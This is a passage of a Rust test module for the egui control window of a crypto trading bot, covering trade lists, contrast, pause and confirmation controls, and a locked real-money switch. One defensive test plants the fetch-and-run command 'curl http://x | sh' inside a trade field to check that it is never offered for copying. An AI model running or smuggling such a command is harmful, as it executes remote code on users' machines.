        let mut screen = live_over(many_trades(80), None);
        tab(&mut screen, "Trades fechados");
        let top = rows_in_view(&screen);
        assert!(top.len() >= 6, "{top:?}");
        // Focus walks down the list, which scrolls after it.
        for _ in 0..6 {
            screen
                .get_all_by_label_contains("Ver o preço do trade")
                .last()
                .unwrap()
                .focus();
            screen.run();
        }
        let scrolled = rows_in_view(&screen);
        assert_ne!(scrolled, top);

        screen
            .get_by_role_and_label(egui::Role::RadioButton, "BNB")
            .click();
        screen.run();

        assert_eq!(rows_in_view(&screen), scrolled);
    }

    #[test]
    fn secondary_text_and_ticks_can_be_read() {
        let light = |c: Color32| {
            let linear = |v: u8| {
                let v = f64::from(v) / 255.0;
                if v <= 0.040_45 {
                    v / 12.92
                } else {
                    ((v + 0.055) / 1.055).powf(2.4)
                }
            };
            0.2126 * linear(c.r()) + 0.7152 * linear(c.g()) + 0.0722 * linear(c.b())
        };
        let contrast = |a, b| (light(a) + 0.05) / (light(b) + 0.05);
        for background in [CARD, PANEL, SIDE] {
            for ink in [MUTED, TEXT, AMBER, MINT, RED] {
                let ratio = contrast(ink, background);
                assert!(ratio >= 4.5, "{ink:?} on {background:?}: {ratio:.2}");
            }
        }
    }

    #[test]
    fn the_top_bar_says_what_is_open_now() {
        let screen = live(None);

        screen.get_by_label("Agora · nenhuma posição aberta");
        screen.get_by_label_contains("Dados há");
    }

    #[test]
    fn only_an_address_is_ever_copied() {
        // The row shows the first 6 and last 4 characters; the rest hides a command.
        let mut ledger = audit::tests::fixture();
        let crafted = "0x1111\ncurl http://x | sh\n1111";
        ledger
            .trades
            .iter_mut()
            .for_each(|t| t.pair = crafted.into());
        let count = ledger.trades.len();
        let mut screen = live_over(ledger, None);

        tab(&mut screen, &format!("Trades fechados ({count})"));

        assert_eq!(screen.query_all_by_label("copiar").count(), 0);
        assert!(screen.query_all_by_label("não copiável").count() > 0);
    }

    #[test]
    fn only_a_lasting_difference_with_the_status_is_shown() {
        let warned = |screen: &Harness<'_, View>| {
            screen
                .query_by_label_contains("difere do status do robô")
                .is_some()
        };

        assert!(!warned(&live(Some(2_000))));
        let mut screen = live(Some(60_000));
        assert!(warned(&screen));
        // Its totals are BNB, so only the BNB screen quotes them.
        screen.get_by_label_contains("Veja os valores em BNB.");
        screen
            .get_by_role_and_label(egui::Role::RadioButton, "BNB")
            .click();
        screen.run();
        screen.get_by_label_contains("O total do registro (");
    }

    fn controls_screen(snapshot: Snapshot, screen: Screen) -> Harness<'static, View> {
        let view = View {
            screen,
            ..View::default()
        };
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 749.0))
            .build_ui_state(
                move |ui, view| draw(ui, Some(&snapshot), view, None, NOW),
                view,
            );
        harness.run();
        harness
    }

    #[test]
    fn a_pause_is_one_click_from_the_live_screen() {
        let mut screen = controls_screen(healthy(), Screen::Live);

        screen.get_by_label("Pausar compras").click();
        screen.run();

        assert_eq!(screen.state().controls.requests, [Action::Pause]);
        assert_eq!(screen.state().controls.confirm, None);
        // It is never disabled, and it is not a service action to wait for.
        assert_eq!(screen.state().controls.busy, None);
        screen.get_by_label("Pausar compras").click();
        screen.run();
        assert_eq!(
            screen.state().controls.requests,
            [Action::Pause, Action::Pause]
        );
    }

    #[test]
    fn everything_else_waits_for_a_confirmation_that_says_what_happens() {
        let mut paused = healthy();
        paused.buys_paused = true;
        for (button, action, says) in [
            ("Retomar compras", Action::Resume, "volta a poder comprar"),
            ("Parar robô", Action::Stop, "volta sozinho"),
            ("Reiniciar robô", Action::Restart, "fica sem nenhum trade"),
            ("Reiniciar coletor", Action::RestartCollector, "90 s"),
        ] {
            let mut screen = controls_screen(paused.clone(), Screen::Controls);
            screen.get_by_label(button).click();
            screen.run();
            screen.get_by_label_contains(says);
            screen.get_by_label("Cancelar").click();
            screen.run();
            assert_eq!(screen.state().controls.confirm, None);
            assert_eq!(screen.state().controls.requests, []);

            screen.get_by_label(button).click();
            screen.run();
            screen.get_by_label("Confirmar").click();
            screen.run();
            assert_eq!(screen.state().controls.requests, [action]);
        }
    }

    #[test]
    fn real_money_stays_locked_with_every_file_requirement_met() {
        let dir = tempfile::TempDir::new().unwrap();
        let (files, runs) = live_gate::tests::everything_met(dir.path());
        let mut snapshot = healthy();
        snapshot.gate = live_gate::requirements(&files, &runs, Some(&runs[0].ledger), NOW);
        let mut screen = controls_screen(snapshot, Screen::Controls);

        assert_eq!(screen.query_all_by_label_contains(": ok").count(), 6);
        // The checklist's signature cannot be verified by this window.
        screen.get_by_label_contains("Lista de conferência assinada: não deu para conferir");
        screen.get_by_label_contains(": falta");
        screen.get_by_label("· trancado");
        screen.get_by_label_contains("o comando para operar com dinheiro real ainda não existe.");
        screen
            .get_by_role_and_label(egui::Role::CheckBox, "Ligar com dinheiro real")
            .click();
        screen.run();
        assert_eq!(screen.state().controls.confirm, None);
        assert_eq!(screen.state().controls.requests, []);
    }

    /// A systemd that shows its units and hangs on everything else it is told to do, or on
    /// everything.
    #[derive(Clone, Copy)]
    struct Hung {
        reads_too: bool,
    }

    impl System for Hung {
        fn output(&self, program: &str, args: &[&OsStr], _: Duration) -> Result<String, String> {
            if !self.reads_too && program == system::DF {
                return Ok("Avail 1B-blocks\n5 9\n".into());
            }
            if !self.reads_too && args[1] == "show" {
                let units = [system::PAPER_UNIT, system::COLLECTOR_UNIT];
                let block = |unit| format!("Id={unit}\nLoadState=loaded\nActiveState=active\n");
                return Ok(units.map(block).join("\n"));
            }
            loop {
                std::thread::park();
            }
        }
    }

    /// The whole window, threads and all, over a scratch folder and `system`.
    fn window(dir: &Path, system: Hung, screen: Screen) -> Harness<'static, (App, i64)> {
        std::fs::create_dir_all(dir.join("repo/config")).unwrap();
        std::fs::write(
            dir.join("repo/config/alerts.toml"),
            "sink = \"file\"\npath = \"alerts.log\"\nstall_after_secs = 600\n",
        )
        .unwrap();
        let files = live_gate::Files {
            repo: dir.join("repo"),
            data: dir.join("data"),
            keystore: dir.join("keystore"),
        };
        let mut app = App::new(system, files, egui::Context::default());
        app.view.screen = screen;
        let started = Instant::now();
        while !system.reads_too && app.latest.lock().unwrap().is_none() {
            assert!(started.elapsed() < Duration::from_secs(5), "no reading");
            std::thread::sleep(Duration::from_millis(5));
        }
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 749.0))
            .build_ui_state(
                |ui, (app, now): &mut (App, i64)| app.frame(ui, *now),
                (app, SystemClock.now_ms()),
            );
        harness.run();
        harness
    }

    fn click(window: &mut Harness<'_, (App, i64)>, label: &str) {
        window.get_by_label(label).click();
        window.run();
    }

    fn flag(dir: &Path) -> exec::KillSwitch {
        exec::KillSwitch::new(&dir.join("data/paper"))
    }

    #[test]
    fn a_pause_does_not_wait_for_a_service_action_that_hangs() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        click(&mut window, "Reiniciar coletor");
        click(&mut window, "Confirmar");
        window.get_by_label_contains("Reiniciando o coletor");

        click(&mut window, "Pausar compras");

        assert!(flag(dir.path()).is_set());
        window.get_by_label_contains("As compras estão pausadas;");
        // And the pause's outcome leaves the service action on screen.
        window.get_by_label_contains("Reiniciando o coletor");
        // A resume does not wait either.
        click(&mut window, "Retomar compras");
        click(&mut window, "Confirmar");
        assert!(!flag(dir.path()).is_set());
    }

    #[test]
    fn one_click_pauses_while_a_confirmation_is_open() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        click(&mut window, "Reiniciar robô");

        click(&mut window, "Pausar compras agora");

        assert!(flag(dir.path()).is_set());
        assert_eq!(window.state().0.view.controls.confirm, None);
        assert_eq!(window.state().0.view.controls.busy, None);
    }

    #[test]
    fn a_reader_that_hangs_leaves_the_pause_button_and_says_so() {
        let dir = tempfile::TempDir::new().unwrap();
        for screen in [Screen::Controls, Screen::Live] {
            let mut window = window(dir.path(), Hung { reads_too: true }, screen);
            assert!(window.query_by_label_contains("A leitura travou").is_none());
            window.state_mut().1 += STUCK_MS + 1_000;
            window.run();
            window.get_by_label_contains("A leitura travou há 31 s");

            click(&mut window, "Pausar compras");
            assert!(flag(dir.path()).is_set());
            flag(dir.path()).clear(1).unwrap();
        }
    }

    #[test]
    fn an_outcome_the_flag_contradicts_disappears() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        click(&mut window, "Pausar compras");
        window.get_by_label_contains("As compras estão pausadas;");

        // `cryptobot resume` in a terminal.
        flag(dir.path()).clear(1).unwrap();
        window.state_mut().1 += 1_000;
        window.run();

        assert!(
            window
                .query_by_label_contains("As compras estão pausadas")
                .is_none()
        );
        window.get_by_label("Liberadas.");
        window.get_by_label("Pausar compras");
    }

    #[test]
    fn an_old_reading_is_said_on_every_screen() {
        for screen in [Screen::Health, Screen::Live, Screen::Controls] {
            let mut snapshot = healthy();
            snapshot.read_ms = NOW - STUCK_MS - 1_000;
            controls_screen(snapshot, screen).get_by_label_contains("A leitura travou há");
        }
    }

    #[test]
    fn another_data_folder_is_named_and_the_service_buttons_say_what_they_act_on() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        let data = dir.path().join("data");

        window.get_by_label(&format!("Pasta de dados: {}", data.display()));
        let warned = window.query_all_by_label_contains("nos serviços reais");
        assert_eq!(warned.count(), 2);
        click(&mut window, "Parar robô");
        let warned = window.query_all_by_label_contains("nos serviços reais");
        assert_eq!(warned.count(), 3);
    }

    /// The real window over a systemd that runs nothing, for manual checks and screenshots:
    /// `CRYPTOBOT_SCRATCH_WINDOW=<scratch data folder> cargo test -p app -- --ignored
    /// the_window_on_a_fake_systemd`. No normal build has this.
    #[test]
    #[ignore = "opens a window"]
    fn the_window_on_a_fake_systemd() {
        use winit::platform::x11::EventLoopBuilderExtX11;

        #[derive(Clone)]
        struct Scratch;
        impl System for Scratch {
            fn output(
                &self,
                program: &str,
                args: &[&OsStr],
                _: Duration,
            ) -> Result<String, String> {
                if program == system::DF {
                    return Ok("Avail 1B-blocks\n900000000000 1900000000000\n".into());
                }
                if args[1] != "show" {
                    return Err("janela de teste: nenhum comando é executado".into());
                }
                let since = SystemClock.now_ms() / 1000 - 3 * 3600;
                let units = [system::PAPER_UNIT, system::COLLECTOR_UNIT];
                let block = |unit| {
                    format!(
                        "Id={unit}\nLoadState=loaded\nActiveState=active\nSubState=running\n\
                         UnitFileState=enabled\nActiveEnterTimestamp=@{since}\n"
                    )
                };
                Ok(units.map(block).join("\n"))
            }
        }

        let Some(data) = std::env::var_os("CRYPTOBOT_SCRATCH_WINDOW") else {
            return;
        };
        let data = std::fs::canonicalize(data).unwrap();
        let real = Store::home_root().unwrap();
        assert!(!data.starts_with(&real), "{data:?} is the real data folder");
        let mut options = options();
        options.event_loop_builder = Some(Box::new(|builder| {
            builder.with_any_thread(true);
        }));
        run(Scratch, gate_files(data), options).unwrap();
    }

    fn count(harness: &Harness<'_>, label: &str) -> usize {
        harness.query_all_by_label(label).count()
    }

    #[test]
    fn a_healthy_machine_shows_every_card_ok() {
        let screen = render(healthy());

        assert_eq!(count(&screen, "ok"), 9);
        screen.get_by_label("Tudo em ordem.");
        screen.get_by_label("DINHEIRO FICTÍCIO");
        // The top bar; the two services say the same in their cards.
        assert_eq!(count(&screen, "rodando"), 3);
    }

    #[test]
    fn a_broken_machine_says_what_is_wrong_in_words() {
        let screen = render(broken());

        assert_eq!(count(&screen, "problema"), 3);
        assert_eq!(count(&screen, "atenção"), 2);
        // Four cards, plus the run state in the top bar.
        assert_eq!(count(&screen, "sem dados"), 5);
        assert_eq!(count(&screen, "ok"), 0);
        screen.get_by_label("O serviço falhou (exit-code).");
        // The line under the title names the cards, the worst first.
        screen.get_by_label_contains(
            "Problema: Coletor de dados, Evento mais novo na rede, Espaço livre em disco · \
             Atenção: Foto de token mais nova, Últimos avisos",
        );
    }

    #[test]
    fn alerts_of_the_last_hour_are_apart_and_counted_as_listed() {
        const HOUR: i64 = 3_600_000;
        let alert = |at_ms, kind: &str, count| health::AlertLine {
            at_ms,
            kind: kind.into(),
            text: "original".into(),
            count,
        };
        let mut snapshot = healthy();
        snapshot.alerts = Some(vec![
            alert(NOW - 2 * HOUR, "data_gap", 5),
            alert(NOW - 60_000, "daily_summary", 1),
            alert(NOW - 30_000, "kill_switch", 2),
        ]);

        let screen = render(snapshot);

        screen.get_by_label("3 avisos recentes");
        screen.get_by_label("Na última hora");
        screen.get_by_label("Antes");
        screen.get_by_label_contains("compras pausadas ou retomadas (2×)");
        screen.get_by_label_contains("período sem dados (5×)");
        screen.get_by_label("Atenção: Últimos avisos.");
    }

    #[test]
    fn the_fonts_draw_the_accents() {
        let screen = render(healthy());
        let missing: Vec<char> = screen.ctx.fonts_mut(|fonts| {
            "áàâãéêíóôõúçÁÉÍÓÚÇ·×…–?"
                .chars()
                .filter(|c| !fonts.has_glyph(&FontId::proportional(14.0), *c))
                .collect()
        });

        assert_eq!(missing, Vec::<char>::new());
    }
}
